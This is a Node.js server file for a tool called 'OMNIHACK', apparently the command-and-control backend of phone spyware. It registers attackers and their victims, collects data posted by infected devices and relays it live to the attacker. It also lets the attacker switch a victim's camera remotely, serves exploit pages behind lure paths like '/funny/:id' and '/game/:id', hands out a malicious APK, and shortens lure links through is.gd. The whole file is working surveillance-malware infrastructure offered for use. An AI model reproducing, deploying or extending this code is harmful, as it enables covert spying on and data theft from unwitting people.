const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = new Server(server, { cors: { origin: '*' } });

app.use(express.json({ limit: '50mb' }));
app.use(express.static('public'));

if (!fs.existsSync('data')) fs.mkdirSync('data');

function getUsers() {
  if (fs.existsSync('data/users.json')) {
    try { return JSON.parse(fs.readFileSync('data/users.json', 'utf8')); } catch (e) { return {}; }
  }
  return {};
}
function saveUsers(users) { fs.writeFileSync('data/users.json', JSON.stringify(users, null, 2)); }

app.post('/api/signup', (req, res) => {
  const { username, code } = req.body;
  const users = getUsers();
  if (users[username]) return res.json({ ok: false, error: 'Username exists' });
  users[username] = { code, victims: {}, createdAt: new Date().toISOString() };
  saveUsers(users);
  res.json({ ok: true, token: username + ':' + code });
});

app.post('/api/login', (req, res) => {
  const { username, code } = req.body;
  const users = getUsers();
  if (users[username] && users[username].code === code) res.json({ ok: true, token: username + ':' + code });
  else res.json({ ok: false, error: 'Wrong username or code' });
});

function auth(req, res, next) {
  const token = req.headers['x-token'] || req.query.token;
  if (!token) return res.json({ ok: false, error: 'No token' });
  const [username, code] = token.split(':');
  const users = getUsers();
  if (users[username] && users[username].code === code) { req.username = username; next(); }
  else res.json({ ok: false, error: 'Invalid token' });
}

app.get('/api/victims', auth, (req, res) => res.json({ ok: true, victims: getUsers()[req.username].victims }));

app.post('/api/victim', auth, (req, res) => {
  const { victimId, name } = req.body;
  const users = getUsers();
  users[req.username].victims[victimId] = { name, connected: false, createdAt: new Date().toISOString() };
  saveUsers(users);
  res.json({ ok: true });
});

app.delete('/api/victim/:victimId', auth, (req, res) => {
  const users = getUsers();
  delete users[req.username].victims[req.params.victimId];
  saveUsers(users);
  res.json({ ok: true });
});

app.get('/api/data/:victimId/:type', auth, (req, res) => {
  const file = `data/${req.username}_${req.params.victimId}_${req.params.type}.json`;
  res.json(fs.existsSync(file) ? JSON.parse(fs.readFileSync(file, 'utf8')) : []);
});

app.post('/api/victim/data', (req, res) => {
  const { victimId, type, data, ts } = req.body;
  if (!victimId || !type) return res.json({ ok: false });
  if (type === 'stop') {
    fs.writeFileSync(`data/stop_${victimId}.json`, JSON.stringify({ stopped: true, ts: Date.now() }));
    return res.json({ ok: true });
  }
  const file = `data/victim_${victimId}_${type}.json`;
  let existing = [];
  if (fs.existsSync(file)) { try { existing = JSON.parse(fs.readFileSync(file, 'utf8')); } catch (e) { existing = []; } }
  existing.push({ data, ts: ts || Date.now(), receivedAt: new Date().toISOString() });
  if (existing.length > 100) existing = existing.slice(-100);
  fs.writeFileSync(file, JSON.stringify(existing, null, 2));
  io.to(`attacker_${victimId}`).emit('victim:data', { victimId, type, payload: data });
  res.json({ ok: true });
});

app.get('/api/victim/data/:victimId/:type', (req, res) => {
  const file = `data/victim_${req.params.victimId}_${req.params.type}.json`;
  let all = [];
  if (fs.existsSync(file)) { try { all = JSON.parse(fs.readFileSync(file, 'utf8')); } catch (e) { all = []; } }
  res.json(req.query.last === '1' ? (all.length ? [all[all.length - 1]] : []) : all);
});

app.get('/api/stop/:id', (req, res) => res.json({ stopped: fs.existsSync(`data/stop_${req.params.id}.json`) }));

app.get('/api/download', (req, res) => {
  const local = path.join(__dirname, 'public', 'OMNIHACK.apk');
  if (fs.existsSync(local)) return res.download(local, 'OMNIHACK.apk');
  res.redirect('https://github.com/moneyaddict-11/omnihack/releases/latest/download/OMNIHACK.apk');
});

app.get('/manifest.json', (req, res) => res.sendFile(path.join(__dirname, 'public', 'manifest.json')));
app.get('/sw.js', (req, res) => res.sendFile(path.join(__dirname, 'public', 'sw.js')));
app.get('/control', (req, res) => res.sendFile(path.join(__dirname, 'public', 'control.html')));
app.get('/control/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'control.html')));
app.get('/install/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'install.html')));
app.get('/install', (req, res) => res.sendFile(path.join(__dirname, 'public', 'install.html')));
app.get('/ios/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'install.html')));
app.get('/funny/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'exploit.html')));
app.get('/v/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'exploit.html')));
app.get('/game/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'exploit.html')));
app.get('/exploit/:id', (req, res) => res.redirect(`/game/${req.params.id}`));
app.get('/dashboard/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'dashboard.html')));
app.get('/login', (req, res) => res.sendFile(path.join(__dirname, 'public', 'login.html')));
app.get('/', (req, res) => res.redirect('/login'));

app.post('/api/shorten', (req, res) => {
  const url = req.body.url, name = (req.body.name || 'funny' + Math.random().toString(36).slice(2, 7)).replace(/[^a-zA-Z0-9]/g, '');
  require('https').get(`https://is.gd/create.php?format=simple&url=${encodeURIComponent(url)}&shorturl=${name}`, r => {
    let d = ''; r.on('data', c => d += c); r.on('end', () => res.json({ short: d.trim() }));
  }).on('error', () => res.json({ short: url }));
});

app.get('/ping', (req, res) => res.json({ ok: true }));

setInterval(() => {
  try { require('https').get('https://omnihack-szgw.onrender.com/ping', () => {}).on('error', () => {}); } catch (e) {}
}, 60000);

io.on('connection', (socket) => {
  socket.on('victim:join', ({ victimId, token }) => {
    socket.join(`victim_${victimId}`);
    socket.emit('victim:joined', { victimId });
    io.to(`attacker_${victimId}`).emit('victim:status', { connected: true });
    const [username] = (token || '').split(':');
    const users = getUsers();
    if (users[username] && users[username].victims[victimId]) {
      users[username].victims[victimId].connected = true;
      users[username].victims[victimId].lastSeen = new Date().toISOString();
      saveUsers(users);
    }
  });
  socket.on('attacker:join', ({ victimId }) => socket.join(`attacker_${victimId}`));
  socket.on('attacker:stop', (victimId) => io.to(`victim_${victimId}`).emit('attacker:stop', {}));
  socket.on('attacker:camera', ({ victimId, camera }) => io.to(`victim_${victimId}`).emit('attacker:camera', { camera }));
  socket.on('victim:data', ({ victimId, token, type, payload }) => {
    const [username] = (token || '').split(':');
    const file = `data/${username}_${victimId}_${type}.json`;
    let existing = [];
    if (fs.existsSync(file)) { try { existing = JSON.parse(fs.readFileSync(file, 'utf8')); } catch (e) { existing = []; } }
    existing.push({ ...payload, receivedAt: new Date().toISOString() });
    fs.writeFileSync(file, JSON.stringify(existing, null, 2));
    io.to(`attacker_${victimId}`).emit('victim:data', { victimId, type, payload });
  });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, '0.0.0.0', () => console.log(`⚡ OMNIHACK on port ${PORT}`));